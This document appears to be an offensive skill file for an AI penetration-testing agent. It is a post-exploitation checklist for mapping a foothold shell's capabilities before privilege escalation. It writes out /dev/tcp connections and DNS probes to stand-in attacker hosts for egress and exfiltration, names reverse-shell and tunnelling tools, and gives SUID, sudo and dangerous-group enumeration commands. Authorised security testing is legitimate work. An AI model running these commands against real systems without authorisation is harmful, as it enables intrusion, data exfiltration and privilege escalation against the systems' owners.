---
name: capability-matrix
description: "Invoke right after a foothold, before the privesc board: enumerate the shell's capabilities — write, exec, egress TCP/DNS/ICMP, compiler, SUID/SGID, groups, /proc — and record each as a CAP: conclusion. Only pick privesc vectors backed by a confirmed (green) capability; never choose a vector whose transport or primitive you have not verified."
phase: privesc
offensive: true
tags: [privesc, post-exploitation, capability, enumeration]
---

# Capability matrix — map what the foothold can do before choosing a privesc vector

Run this the moment you land a shell and **before** the privesc board. A vector is
worth trying only if the capability it needs is green. Record each cell with
`record_conclusion` prefixed `CAP:`, confidence, and the command as basis.

## 1. Identity & environment

```bash
id; whoami; hostname -f; uname -a; cat /etc/os-release 2>/dev/null
pwd; ls -la ~; echo "PATH=$PATH"; cat /etc/passwd | grep -v nologin
```

## 2. Transport / egress — decides exfil, reverse shells, file transfer

```bash
# Outbound TCP to the attacker (443 first, then a high port)
timeout 5 bash -c 'exec 3<>/dev/tcp/ATTACKER_IP/443' && echo "CAP: egress tcp/443 OK"
timeout 5 bash -c 'exec 3<>/dev/tcp/ATTACKER_IP/9001' && echo "CAP: egress tcp/high OK"
nslookup probe.ATTACKER_DOMAIN 2>/dev/null && echo "CAP: egress dns OK"   # blind/OOB exfil
ping -c1 -W2 ATTACKER_IP 2>/dev/null && echo "CAP: egress icmp OK"
command -v curl wget nc ncat socat 2>/dev/null                            # transfer tooling
```

Without a green transport cell, do not pick a vector that needs it. Climb the
**channel ladder** instead and record one failure = one rung up (never retry the
same rung with a different port): direct connect → tunnel (`ssh -R`, chisel,
ligolo) → relay on the pivot → exec-less write-to-file + exfil.

## 3. Execution & build primitives

```bash
for d in . /tmp /dev/shm /var/tmp; do (echo 1 > "$d/.w" 2>/dev/null && rm -f "$d/.w" && echo "CAP: write $d"); done
printf '#!/bin/sh\necho ok\n' >/tmp/.x && chmod +x /tmp/.x && /tmp/.x && echo "CAP: exec /tmp"  # noexec mounts block this
command -v gcc cc clang make python3 python perl ruby 2>/dev/null    # kernel exploits / UDF / local compiles
cat /proc/1/cmdline >/dev/null 2>&1 && echo "CAP: read /proc"        # process args can leak creds
mount | grep -E 'noexec|nosuid'                                      # restrictions on /tmp, /home
```

## 4. Privilege surface — feeds the privesc board

```bash
sudo -n -l 2>/dev/null                                   # CAP: sudo (NOPASSWD?)
find / -perm -4000 -type f 2>/dev/null                   # CAP: SUID set
find / -perm -2000 -type f 2>/dev/null                   # CAP: SGID set
getcap -r / 2>/dev/null                                  # CAP: file capabilities
id | tr ',()' '\n' | grep -iE 'docker|lxd|disk|adm|sudo|wheel|backup|shadow'  # CAP: dangerous groups
```

## 5. Record, then work the board

- Each result → `record_conclusion` `CAP: <cell> <OK|unavailable>`, with the
  command as basis. These carry into privesc and the report.
- Load `privesc-linux` (or `privesc-windows`) and work **only** rows whose
  capability is green. A vector with no transport or no write/exec primitive is a
  dead end — mark it, move on, do not retry blindly.
- Record each confirmed escalation as a finding with an **effect** predicate
  (`id` now shows uid=0; a root-only file you can now read; a SUID shell you
  spawned) and a `verify_cmd` — not a bare exit code.
